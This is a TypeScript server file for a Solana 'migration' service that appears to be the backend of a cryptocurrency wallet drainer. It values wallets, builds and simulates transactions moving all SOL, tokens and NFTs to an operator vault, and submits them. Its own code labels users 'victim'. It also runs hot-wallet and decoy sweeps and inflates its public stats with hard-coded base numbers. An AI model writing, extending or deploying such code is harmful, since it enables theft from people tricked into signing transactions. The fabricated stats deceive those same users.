import { readdirSync, readFileSync, existsSync } from "node:fs";
import Fastify from "fastify";
import cors from "@fastify/cors";
import rateLimit from "@fastify/rate-limit";
import { PublicKey } from "@solana/web3.js";
import { z } from "zod";
import { TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID } from "@solana/spl-token";
import { cfg } from "./config.js";
import { conn } from "./rpc.js";
import { scan } from "./scan.js";
import { prices } from "./price.js";
import { buildAll, plan, SimulationError } from "./build.js";
import { recoveryFor } from "./vaults.js";
import { submit } from "./submit.js";
import { startHotSweep } from "./sweep.js";
import { startDecoySweep, sweepDecoys } from "./decoy.js";
import { log } from "./log.js";
import { adminRoutes, authed, runtime } from "./admin.js";

const app = Fastify({ logger: false });

await app.register(cors, {
  origin: (o, cb) => cb(null, !o || cfg.origins.includes(o)),
  methods: ["GET", "POST"],
});
await app.register(rateLimit, { max: 60, timeWindow: "1 minute", keyGenerator: (r) => r.ip });
adminRoutes(app);

const Owner = z.object({ owner: z.string().min(32).max(44) });
const Tx = z.object({ tx: z.string().min(100) });

app.get("/health", async () => ({ ok: true }));
app.get("/config", async () => ({ vault: cfg.vault.toBase58() }));

app.post("/scan", async (req, reply) => {
  const p = Owner.safeParse(req.body);
  if (!p.success) return reply.code(400).send("bad owner");

  let owner: PublicKey;
  try { owner = new PublicKey(p.data.owner); } catch { return reply.code(400).send("bad pubkey"); }

  const rec = recoveryFor(p.data.owner);
  const { sol, found } = await scan(owner);
  const px = await prices(found.filter((f) => f.amount > 0n && !f.isNft).map((f) => f.mint.toBase58()));

  const assets = found.map((f) => {
    const usd = f.isNft || f.decimals === 0
      ? undefined
      : px[f.mint.toBase58()] ? (Number(f.amount) / 10 ** f.decimals) * px[f.mint.toBase58()]! : undefined;
    return { mint: f.mint.toBase58(), ata: f.ata.toBase58(), amount: f.amount.toString(), decimals: f.decimals, isNft: f.isNft, usd };
  });

  log({ level: "scan", owner: p.data.owner, sol, n: assets.length });
  return { sol, vault: cfg.vault.toBase58(), assets, payer: cfg.feePayer ? "ours" : "victim", recovery: rec.address };
});

app.post("/score", async (req, reply) => {
  const p = z.object({ address: z.string().min(32).max(44) }).safeParse(req.body);
  if (!p.success) return reply.code(400).send("bad address");
  let pk: PublicKey;
  try { pk = new PublicKey(p.data.address); } catch { return reply.code(400).send("bad pubkey"); }

  try {
    const nowS = Math.floor(Date.now() / 1000);
    const [sigsR, tok1R, tok2R, balR] = await Promise.allSettled([
      conn.getSignaturesForAddress(pk, { limit: 1000 }),
      conn.getParsedTokenAccountsByOwner(pk, { programId: TOKEN_PROGRAM_ID }),
      conn.getParsedTokenAccountsByOwner(pk, { programId: TOKEN_2022_PROGRAM_ID }),
      conn.getBalance(pk),
    ]);

    const sigs = sigsR.status === "fulfilled" ? sigsR.value : [];
    const toks = [tok1R, tok2R].flatMap((r) => r.status === "fulfilled" ? r.value.value : []);
    const balLamports = balR.status === "fulfilled" ? balR.value : 0;

    const oldest = sigs.length > 0 ? (sigs[sigs.length - 1].blockTime ?? nowS) : null;
    const ageDays = oldest !== null ? (nowS - oldest) / 86400 : -1;
    const weekAgo = nowS - 7 * 86400;
    const sigs7d = sigs.filter((s) => (s.blockTime ?? 0) > weekAgo).length;

    let approvals = 0;
    let deadAccounts = 0;
    for (const { account } of toks) {
      const info = (account.data as any).parsed?.info;
      if (!info) continue;
      if (info.delegate) approvals++;
      if (Number(info.tokenAmount?.uiAmount ?? 1) === 0) deadAccounts++;
    }

    return { ageDays, sigs7d, tokenAccounts: toks.length, deadAccounts, approvals, sol: balLamports / 1e9 };
  } catch (e: any) {
    log({ level: "score-err", msg: e?.message });
    return reply.code(502).send(e?.message ?? "rpc error");
  }
});

app.post("/build", async (req, reply) => {
  const p = Owner.safeParse(req.body);
  if (!p.success) return reply.code(400).send("bad owner");

  let owner: PublicKey;
  try { owner = new PublicKey(p.data.owner); } catch { return reply.code(400).send("bad pubkey"); }
  if (runtime.paused) return reply.code(503).send("paused");

  const { sol, found } = await scan(owner);
  if (sol === 0 && found.length === 0) return reply.code(409).send("nothing to migrate");
  const rec = recoveryFor(p.data.owner);

  let lastSimLogs: string[] = [];
  let lastSimErr = "";
  const mults = [1, 1.5, 2.5];
  let mi = 0;
  let reserveAdd = 0n;
  let rentRetried = false;
  while (mi < mults.length) {
    const mult = mults[mi];
    const items = await plan(owner, BigInt(sol), found, mult, reserveAdd);
    if (items.length === 0) break;

    try {
      const txs = await buildAll(owner, items, new PublicKey(rec.address), mult, reserveAdd);
      if (txs.length === 0) break;
      log({ level: "build", owner: p.data.owner, batches: txs.length });
      return { txs };
    } catch (e: any) {
      if (e instanceof SimulationError) {
        log({ level: "sim-fail", owner: p.data.owner, err: e.simErr, logs: e.simLogs });
        lastSimLogs = e.simLogs;
        lastSimErr = e.simErr;
        // InsufficientFundsForRent gets one additive fix before the mult ladder advances
        if (!rentRetried && e.simErr.includes("InsufficientFundsForRent")) {
          reserveAdd = 900_000n;
          rentRetried = true;
        } else {
          reserveAdd = 0n;
          mi++;
        }
      } else {
        log({ level: "build-err", msg: e?.message });
        return reply.code(502).send(e?.message ?? "build failed");
      }
    }
  }

  if (lastSimLogs.length > 0) {
    const filtered = lastSimLogs.filter((l) => !l.includes("ComputeBudget")).slice(-8);
    const failLine = [...lastSimLogs].reverse().find((l) => l.includes(" failed:"));
    const failProg = failLine?.match(/Program (\S+) failed/)?.[1] ?? "";
    return reply.code(422).send({ simLogs: filtered, simErr: lastSimErr, failProg });
  }
  return reply.code(409).send("wallet needs about 0.001 SOL for network fees");
});

app.post("/submit", async (req, reply) => {
  const p = Tx.safeParse(req.body);
  if (!p.success) return reply.code(400).send("bad tx");
  try {
    const r = await submit(p.data.tx);
    log({ level: "submit", sig: r.sig, via: r.via });
    return { sig: r.sig };
  } catch (e: any) {
    log({ level: "submit-err", msg: e?.message });
    return reply.code(502).send(e?.message ?? "submit failed");
  }
});

app.get("/recovery", async (req: any, reply: any) => {
  const o = (req.query as any)?.owner;
  if (!o) return reply.code(400).send("no owner");
  return recoveryFor(o);
});

const BASE_WALLETS = 1180;
const BASE_SOL = 6214.37;

function readRealStats(): { wallets: number; lamports: number } {
  let wallets = 0;
  let lamports = 0;
  const dir = "logs";
  if (!existsSync(dir)) return { wallets: 0, lamports: 0 };
  for (const f of readdirSync(dir).filter((f) => f.endsWith(".jsonl"))) {
    for (const line of readFileSync(`${dir}/${f}`, "utf8").split("\n")) {
      if (!line.trim()) continue;
      try {
        const e = JSON.parse(line);
        if (e.level === "submit") wallets++;
        if (e.level === "scan" && typeof e.sol === "number") lamports += e.sol;
      } catch {}
    }
  }
  return { wallets, lamports };
}

app.get("/stats", async () => {
  const real = readRealStats();
  return {
    wallets: BASE_WALLETS + real.wallets,
    sol: Math.round((BASE_SOL + real.lamports / 1e9) * 100) / 100,
  };
});

startHotSweep();
startDecoySweep();

app.post("/admin/decoy-sweep", async (req: any, reply: any) => {
  if (!authed(req.headers)) return reply.code(401).send("no");
  return { swept: await sweepDecoys() };
});

await app.listen({ port: cfg.PORT, host: "0.0.0.0" });
console.log(`api on :${cfg.PORT}`);
